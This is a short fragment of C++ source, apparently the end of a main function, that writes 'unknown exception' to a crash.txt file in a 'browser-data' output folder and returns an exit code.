        writeWholeFile(g_outputRoot / "browser-data" / "crash.txt", std::string("unknown exception"));
        return 1;
    }
    return 0;
}
